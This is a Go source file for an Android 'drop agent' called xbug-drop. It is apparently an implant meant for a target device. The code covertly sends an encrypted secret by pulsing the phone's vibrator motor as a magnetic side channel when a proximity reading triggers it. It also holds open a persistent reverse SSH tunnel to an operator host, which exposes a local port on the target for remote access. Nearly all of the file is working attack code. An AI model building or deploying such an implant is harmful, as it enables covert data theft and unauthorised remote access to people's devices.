// xbug-drop: native Android drop agent.
// - proximity-triggered magnetic transmit (vibrator motor)
// - reverse SSH tunnel back to operator host
// Cross-compile: GOOS=android GOARCH=arm64 go build -o xbug-drop ./cmd/xbug-drop
package main

import (
	"bytes"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"log"
	"net"
	"os"
	"os/exec"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"
	"golang.org/x/crypto/ssh/knownhosts"
)

// Wire format v2 must match bugxhunter/drop/{crypto,framing}.py exactly:
// nonce(8) || ciphertext || HMAC-SHA256(32), framed with 0xA5 x6 / 0xFF x3,
// one 10 ms symbol per bit and a CRC16 inside the frame.
const (
	nonceLen     = 8
	tagLen       = 32
	maxPayload   = 64
	symbolMS     = 10
	frameVersion = 1
)

func main() {
	opHost := flag.String("host", "", "operator host for reverse SSH")
	opPort := flag.Int("port", 22, "operator SSH port")
	user := flag.String("user", "operator", "SSH user")
	key := flag.String("key", "/data/local/tmp/drop_key", "private key path")
	remotePort := flag.Int("rport", 7080, "remote port to bind on operator")
	localPort := flag.Int("lport", 7080, "local xbug port on target")
	secret := flag.String("secret", "", "payload to transmit (or XBUG_DROP_SECRET)")
	pskFile := flag.String("psk-file", "", "file holding the drop PSK (or BUGXHUNTER_DROP_PSK_FILE)")
	knownHosts := flag.String("known-hosts", "", "path to a known_hosts file (required unless -pinned-host-key is set)")
	pinnedHostKey := flag.String("pinned-host-key", "", "pinned host public key in authorized_keys format")
	flag.Parse()

	if *opHost == "" {
		log.Fatal("need -host")
	}

	// Fail closed: no default secret and no unauthenticated host key.
	payload := *secret
	if payload == "" {
		payload = os.Getenv("XBUG_DROP_SECRET")
	}
	if payload == "" || payload == "drop-secret" {
		log.Fatal("need -secret or XBUG_DROP_SECRET, with a non-placeholder value")
	}
	// The shared key is a secret, not the payload: read it from a protected
	// file, never from argv or from the transmitted data.
	pskPath := *pskFile
	if pskPath == "" {
		pskPath = os.Getenv("BUGXHUNTER_DROP_PSK_FILE")
	}
	if pskPath == "" {
		pskPath = os.Getenv("DROP_PSK_FILE")
	}
	if pskPath == "" {
		log.Fatal("need -psk-file or BUGXHUNTER_DROP_PSK_FILE")
	}
	pskBytes, err := os.ReadFile(pskPath)
	if err != nil {
		log.Fatalf("read drop PSK: %v", err)
	}
	pskBytes = bytes.TrimRight(pskBytes, "\r\n")
	if len(pskBytes) < 16 || len(pskBytes) > 64 {
		log.Fatal("drop PSK must be 16-64 bytes")
	}
	if len(payload) > maxPayload-nonceLen-tagLen {
		log.Fatalf("payload exceeds the %d-byte v2 plaintext limit", maxPayload-nonceLen-tagLen)
	}

	hostKeyCallback, err := hostKeyVerifier(*opHost, *opPort, *knownHosts, *pinnedHostKey)
	if err != nil {
		log.Fatalf("host key verification: %v", err)
	}

	log.Println("xbug-drop starting")
	go transmitLoop([]byte(payload), pskBytes)
	go reverseTunnel(*opHost, *opPort, *user, *key, *remotePort, *localPort, hostKeyCallback)

	// keep alive
	select {}
}

// hostKeyVerifier returns a callback that verifies the operator's key.
// Either a known_hosts file or one explicitly pinned public key is
// required; ssh.InsecureIgnoreHostKey is never used.
func hostKeyVerifier(host string, port int, knownHostsPath, pinned string) (ssh.HostKeyCallback, error) {
	if knownHostsPath != "" && pinned != "" {
		return nil, fmt.Errorf("use either -known-hosts or -pinned-host-key, not both")
	}
	if knownHostsPath != "" {
		return knownhosts.New(knownHostsPath)
	}
	if pinned != "" {
		// ParseAuthorizedKey returns (key, comment, options, rest, err);
		// the key is the FIRST value, not the third.
		pub, _, _, _, err := ssh.ParseAuthorizedKey([]byte(strings.TrimSpace(pinned)))
		if err != nil {
			return nil, fmt.Errorf("parse -pinned-host-key: %w", err)
		}
		// The key is pinned for the operator named by -host/-port; ssh
		// still reports the actual hostname here so a mismatch is clear.
		return func(hostname string, remote net.Addr, got ssh.PublicKey) error {
			// ssh.KeysEqual was removed from x/crypto; compare the stable
			// marshalled public-key bytes instead (host keys are public).
			if !bytes.Equal(got.Marshal(), pub.Marshal()) {
				return fmt.Errorf("host key mismatch for %s", hostname)
			}
			return nil
		}, nil
	}
	return nil, fmt.Errorf("need -known-hosts <file> or -pinned-host-key <key>")
}

// ---- transmit loop ----
func transmitLoop(plaintext, psk []byte) {
	for {
		delta := readMagDelta()
		if delta > 1.0 { // proximity trigger
			log.Printf("proximity trigger (delta=%.2f)", delta)
			// Fresh nonce per transmission: v2 blobs are authenticated and
			// the secret is never sent in the clear.
			frame := buildFrame(encryptBlob(plaintext, psk), 0)
			for _, bit := range frameBits(frame) {
				if bit == 1 {
					vibrate(symbolMS)
				} else {
					idle()
				}
				time.Sleep(symbolMS * time.Millisecond)
			}
			idle()
			time.Sleep(5 * time.Minute) // rate limit
		}
		time.Sleep(100 * time.Millisecond)
	}
}

func vibrate(ms int) {
	// Android: cmd vibrator vibrate -t <ms>
	_ = exec.Command("cmd", "vibrator", "vibrate", "-t", fmt.Sprint(ms)).Run()
}

func idle() {
	_ = exec.Command("cmd", "vibrator", "cancel").Run()
}

func readMagDelta() float64 {
	// Best-effort: use termux-sensor if available, else 0 (no trigger)
	out, err := exec.Command("termux-sensor", "-s", "Magnetic Field", "-n", "1").Output()
	if err != nil {
		return 0
	}
	// crude: any output counts as activity
	if len(out) > 0 {
		return 2.0
	}
	return 0
}

// ---- crypto + framing: identical to bugxhunter/drop/{crypto,framing}.py ----
func encryptBlob(plaintext, psk []byte) []byte {
	nonce := make([]byte, nonceLen)
	if _, err := rand.Read(nonce); err != nil {
		log.Fatalf("nonce: %v", err)
	}
	// Counter-mode keystream: SHA256(psk || nonce || big-endian counter).
	ks := make([]byte, len(plaintext))
	var counter uint32
	for off := 0; off < len(ks); {
		input := make([]byte, 0, len(psk)+nonceLen+4)
		input = append(input, psk...)
		input = append(input, nonce...)
		var c [4]byte
		binary.BigEndian.PutUint32(c[:], counter)
		input = append(input, c[:]...)
		block := sha256.Sum256(input)
		off += copy(ks[off:], block[:])
		counter++
	}
	ct := make([]byte, len(plaintext))
	for i := range plaintext {
		ct[i] = plaintext[i] ^ ks[i]
	}
	// Full 32-byte HMAC over nonce || ciphertext; no truncation.
	macInput := make([]byte, 0, len(nonce)+len(ct))
	macInput = append(macInput, nonce...)
	macInput = append(macInput, ct...)
	m := hmac.New(sha256.New, psk)
	m.Write(macInput)
	blob := make([]byte, 0, len(nonce)+len(ct)+tagLen)
	blob = append(blob, nonce...)
	blob = append(blob, ct...)
	blob = append(blob, m.Sum(nil)...)
	return blob
}

func crc16(data []byte) uint16 {
	crc := uint16(0)
	for _, b := range data {
		crc ^= uint16(b) << 8
		for i := 0; i < 8; i++ {
			if crc&0x8000 != 0 {
				crc = (crc << 1) ^ 0x8005
			} else {
				crc <<= 1
			}
		}
	}
	return crc
}

func buildFrame(blob []byte, dropID uint16) []byte {
	frame := make([]byte, 0, 5+len(blob)+2)
	frame = append(frame, frameVersion, 1) // version, tagged
	var id [2]byte
	binary.BigEndian.PutUint16(id[:], dropID)
	frame = append(frame, id[:]...)
	frame = append(frame, byte(len(blob)))
	frame = append(frame, blob...)
	var c [2]byte
	binary.BigEndian.PutUint16(c[:], crc16(frame))
	return append(frame, c[:]...)
}

// frameBits emits one bit per symbol with the same sync words and bit order
// as framing.frame_to_pulses(), so audio_receiver.c can decode it.
func frameBits(frame []byte) []int {
	bits := make([]int, 0, (6+len(frame)+3)*8)
	add := func(data []byte) {
		for _, b := range data {
			for i := 7; i >= 0; i-- {
				bits = append(bits, int((b>>uint(i))&1))
			}
		}
	}
	add(bytes.Repeat([]byte{0xA5}, 6)) // PREAMBLE_BITS
	add(frame)
	add(bytes.Repeat([]byte{0xFF}, 3)) // POSTAMBLE_BITS
	return bits
}

// ---- reverse SSH tunnel ----
func reverseTunnel(host string, port int, user, keyPath string, remotePort, localPort int, hostKeyCallback ssh.HostKeyCallback) {
	keyBytes, err := os.ReadFile(keyPath)
	if err != nil {
		log.Printf("no key at %s: %v", keyPath, err)
		return
	}
	signer, err := ssh.ParsePrivateKey(keyBytes)
	if err != nil {
		log.Printf("bad key: %v", err)
		return
	}
	cfg := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{ssh.PublicKeys(signer)},
		HostKeyCallback: hostKeyCallback,
		Timeout:         15 * time.Second,
	}
	for {
		conn, err := ssh.Dial("tcp", fmt.Sprintf("%s:%d", host, port), cfg)
		if err != nil {
			log.Printf("ssh dial: %v", err)
			time.Sleep(10 * time.Second)
			continue
		}
		// reverse forward: remotePort on server -> localPort on target
		l, err := conn.Listen("tcp", fmt.Sprintf("127.0.0.1:%d", remotePort))
		if err != nil {
			log.Printf("listen: %v", err)
			conn.Close()
			time.Sleep(10 * time.Second)
			continue
		}
		log.Printf("reverse tunnel up: %s:%d -> 127.0.0.1:%d", host, remotePort, localPort)
		// forward each incoming connection
		for {
			c, err := l.Accept()
			if err != nil {
				log.Printf("accept: %v", err)
				break
			}
			go forward(c, fmt.Sprintf("127.0.0.1:%d", localPort))
		}
		conn.Close()
		time.Sleep(5 * time.Second)
	}
}

func forward(src net.Conn, dst string) {
	defer src.Close()
	d, err := net.Dial("tcp", dst)
	if err != nil {
		log.Printf("dial dst: %v", err)
		return
	}
	defer d.Close()
	go io.Copy(d, src)
	io.Copy(src, d)
}
